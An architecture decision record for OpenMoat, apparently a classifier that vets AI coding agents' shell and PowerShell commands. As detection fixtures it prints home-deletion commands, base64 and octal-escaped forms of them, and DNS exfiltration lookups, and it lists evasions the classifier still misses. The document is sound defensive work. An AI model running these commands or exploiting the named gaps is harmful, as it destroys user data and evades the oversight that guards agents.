# ADR-144: PowerShell lines read in full, inline code's literal calls, built lookups, decoys in pieces

Status: accepted · Date: 2026-11-30 · Supersedes: ADR-116 §5 · Builds on ADR-013, ADR-025,
ADR-102, ADR-106, ADR-116, ADR-123

## Context

Five gaps at the edges of the shell classifier were still named in `docs/LIMITS.md` and
`docs/THREAT_MODEL.md`:

1. **PowerShell stayed `unparseable`.** The reader of ADR-116 turns PowerShell statements
   into the POSIX commands that do the same and adds their atoms, but §5 kept every
   PowerShell line `unparseable`, so the agent's own prompt decided `Get-Content
   README.md` and `git status` on Windows, where the same POSIX line is allowed. Here-strings
   were not read, and an `iex` of a literal string was held as code built at run time
   although the line shows all of it. Some forms the reader did read were read more
   loosely than PowerShell runs them: `sc` (`Set-Content` in Windows PowerShell 5.1, the
   service manager `sc.exe` in PowerShell 7) as a file write, `Set-Content env:PATH` as a
   write of a project file named `env:PATH`, a parameter its table did not list as a
   switch, `Start-Process` without its `-RedirectStandardOutput` file, and an
   `-ArgumentList` split at every space (`'-c "rm -rf ~"'` became `-c '"rm'`).
2. **Inline code was scanned, not parsed.** `python3 -c "import os; os.system('rm -rf ~')"`
   and `node -e "require('child_process').execSync('rm -rf ~')"` were left to the agent:
   the scan does not read `~` alone as a path, and the command the call runs was never
   classified.
3. **The obfuscation score could be written to stay under.** Two lines the default policy
   left to the agent, each signal under the threshold of 3: `x=$(echo cm0gLXJmIH4= |
   base64 -d); $x` (a decoder, 1, and a command built by an expansion, 1) and `sh -c
   "$(printf '\162\155 -rf ~')"` (two escaped letters, fewer than the three the escape
   signal needs).
4. **A decoy's value was matched as exact text.** `"OpenMoatDecoy-"'fixture-value…'`,
   `a=…; b=…; echo $a$b` and the value in base64 were not caught, although the classifier
   already undoes quoting and variable splits and the egress checks undo base64.
5. **DNS exfiltration was seen only in a name with a fixed domain.** `dig $(cat host.txt)`,
   `curl https://$(…)/x` and `dig <hex>.exfil.zzz` (a top-level domain OpenMoat does not
   know, so no host) were left to the agent.

## Decision

1. **A PowerShell line the reader reads in full is `Parsed`** (`shell/powershell.rs`), and
   decided as the POSIX line it reads as, as the POSIX shell's lines are. A line with any
   part not read stays `unparseable`, exactly as before (fail closed), and keeps the atoms
   of what was read. This supersedes ADR-116 §5. The reader leaves preview for what it
   reads in full: every form it reads maps to a POSIX command whose rules already decide
   it, every form it does not know is not read, and the default policy's verdicts for
   every PowerShell attack fixture are unchanged or stricter. What it reads:
   - statements (`;`, line breaks), pipelines, `&&` and `||`; backtick escapes; `$env:`
     variables; `$x = 'text'` and `$env:X = 'text'`;
   - here-strings (`@'…'@` literal, `@"…"@` expanding), as one quoted word (`lex.rs`);
   - the cmdlets of its table and their aliases that read, write, remove, copy, list,
     fetch, send and start processes, and a new group that only shapes or prints what it
     is given (`Select-Object`, `Sort-Object`, `Format-Table`, `ConvertFrom-Json`,
     `Get-Date`, `Write-Error`, …), read as `echo` of their words so a variable they show
     is still read;
   - `iex`/`Invoke-Expression` of one literal string, read as the line it is; piped
     input (`… | iex`) is `… | sh` as before; any other argument stays `@opaque-code
     powershell`;
   - `-EncodedCommand` (`powershell`, `pwsh`, any prefix): decoded from base64 of UTF-16LE
     and read as PowerShell, as before. It stays `@opaque-code powershell` (review):
     encoding the command is the technique itself (MITRE ATT&CK T1027.010), and an agent
     has no need for it; a deny in the decoded text still wins;
   - `Start-Process` with `-WorkingDirectory` (`cd D &&`), `-Verb RunAs` (`sudo`), the
     standard stream files (`>`, `2>`, `<`) and an `-ArgumentList` split as the C runtime
     splits a Windows command line; another user (`-Credential`) or another verb is not
     read;
   - `Invoke-WebRequest`/`Invoke-RestMethod` with `-Proxy`, `-Form`, `-Headers`,
     `-Credential` and `-UserAgent` as curl's `-x`, `-F`, `-H`, `-u`, `-A`.

   What it does not read (`names.rs`, and `unparseable` as before): a cmdlet outside its
   table (any `Verb-Noun` name with an approved verb); PowerShell's own aliases and
   functions that would read as a POSIX command of the same name (`sc`, `r`, `kill`,
   `mount`, `sp`, `tee`, `where`, …); Windows programs that share a POSIX tool's name and
   do something else (`expand`, `replace`, `format`, `convert`, `timeout`, `find`, …); a
   parameter the cmdlet's table does not list; a provider path or a UNC path as a cmdlet's
   operand (`Env:PATH`, `HKCU:\…`, `Function:x`, `\\host\share`, `//host/share`), a UNC
   path anywhere; splatting (`@args`), a member or an index of a variable (`$x.Name`,
   `$x[0]`), `--%`; `Import-Module` by name (the module path decides what runs); script
   blocks, parentheses, arrays and `[type]` syntax, as before.

   The hosts that send PowerShell are those whose adapters build `Action::ForeignShell`
   with `openmoat_core::POWERSHELL`: Claude Code's `PowerShell` tool, the Cline CLI,
   GitHub Copilot CLI's `powershell`, Gemini CLI and Qwen Code on Windows, OpenClaw on
   Windows and pi's `powershell`. Antigravity CLI, OpenCode, Crush and goose on Windows
   send their shell under other names, since their documentation does not say which shell
   runs (Git Bash, PowerShell or `cmd`); those stay `unparseable`.

2. **Inline code's literal calls are classified as shell** (`shell/commands/payload/calls.rs`).
   In `python -c` and a here-document Python reads, `os.system`, `os.popen` and
   `subprocess.run`/`call`/`check_call`/`check_output`/`Popen`/`getoutput`/`getstatusoutput`
   given a string literal or a list of them; in Node code that names `child_process`,
   `exec`, `execSync`, `spawn`, `spawnSync`, `execFile` and `execFileSync` given a string,
   or a program and a list. The line each runs is classified at the next depth, so its
   atoms count with the scan's. Only literals are read; a call given anything else is the
   scan's, and one built at run time stays `@opaque-code`. The scan stays as it was. No
   interpreter grammar is added: a call inside a string or a comment is read too, which
   only adds atoms.

3. **`decoded-command`** (`obfuscation/posix.rs`), weight 3: a line that runs a command
   built at run time (an expansion as the command word, `eval`, a shell's `-c` handed a
   substitution) and also decodes (`base64 -d`, `xxd -r`, `openssl … -d`) or writes a
   printable letter as an escape (`\x72`, `\162`). Either alone keeps its old weight.

4. **Decoys are matched through what the classifier undoes** (`canary/views.rs`): the
   text as written, then without quotes, backslashes, backticks, `${IFS}` and the `+`
   joining quoted strings (`\xHH` and `\NNN` as their bytes), then with each variable the
   line sets to literal text (`a=x`, `$a = 'x'`, `export A=x`) put where it is used, and
   the texts `token::decode` finds in each (base64, base64url, hex, URL encoding, nested).

5. **Built and data-shaped lookups** (`shell/lookups.rs`). `@host-data <name>`, which
   `hostname-data` already holds for review (no policy change), also for:
   - a name built from a command's output given to a resolver (`dig`, `nslookup`, `host`,
     `drill`, `kdig`, `delv`, `resolvectl`, `getent`, `ping`, `ping6`, `traceroute`,
     `tracepath`), or in the host of a URL given to an HTTP client (`curl`, `wget`, …),
     whatever follows it; the machine's own name alone (`$(hostname)`, `$(uname -n)`) is
     not data, nor is a port (`http://localhost:$(cat .port)`);
   - a literal name given to a resolver that is not taken for a host (an unknown
     top-level domain) whose labels carry data as ADR-123 defines it;
   - and, for every host (`host/data.rs`, moved from the engine so the shell can use it),
     eight labels or more below the last two, except a reverse lookup's `.arpa`.

   A variable alone (`dig "$DOMAIN"`) is not held: its value is the person's.

## Consequences

- Everyday PowerShell lines are allowed where their POSIX twins are (`Get-Content
  README.md`, `git status; npm ci && npm test`, `Remove-Item -Recurse -Force bin`), instead
  of each asking the person. This is a widening by design, from `defer` to the POSIX
  verdict, and every attack fixture for a form the reader reads is denied or held: deleting
  the home (`Remove-Item`, a literal `iex`, a here-string into `iex`, `Start-Process bash
  -ArgumentList '-c "rm -rf ~"'`), reading a key after `&&`, a backtick-escaped cmdlet, a
  proxy to an unlisted host, a redirect into a shell start-up file, an encoded command.
- The reader's reading is only as true as its tables. A user's PowerShell profile can
  alias any name (`Set-Alias cat Remove-Item`); OpenMoat does not see it. A profile is
  code the person put there; an agent writing one is a write of that file, decided by the
  policy, though the default policy names no Windows start-up file yet (`$PROFILE`, the
  `Startup` folder, the `Run` registry keys).
- Paths stay as the engine matches them; on Windows the CLI matches them case-insensitively
  (`EvalContext::case_insensitive_paths`).
- Inline Python and Node code that runs a denied command is denied as the command typed
  out; code that runs a command it builds stays `opaque-code`; other interpreters (Ruby,
  Perl, PHP) are scanned as before.
- Two obfuscated spellings that stayed under the score are held. The score stays a
  heuristic: a line can still be written to stay under it, and the OS sandbox enforces.
- A decoy value written in pieces the shell joins, or encoded as the egress checks decode,
  is denied by `canary`. Not caught: a value a program rebuilds (`rev`, `tr`, arithmetic)
  or one sent over several calls.
- DNS lookups of a name built from a command's output, or of data-shaped labels under an
  unknown top-level domain, are held. Still not seen: a name held in a variable set
  outside the line, a name inline code or a script builds, and a lookup made by a program
  on its own; under `openmoat run` the sandbox's DNS rules decide those (ADR-135).
- Time per call: none of this runs for a POSIX line without a resolver, an HTTP client or
  inline code, except the check that the program is one of them. Measured with the
  default policy, `CompiledPolicy::decide` in a release build, 2,000 calls each, on a
  development Mac with other builds running (so a few tens of microseconds is noise):
  `git status` 48 µs before and 42 µs after; `dig +short github.com` 78 and 61 µs;
  `python3 -c "…subprocess.run(['git','status'])"` 273 and 274 µs, the nested line
  included; the PowerShell `Get-ChildItem -Recurse -Filter *.cs src | Select-Object
  -First 5` 365 and 340 µs. Against about 39 ms per decision end to end (ADR-130), no
  change is measurable.
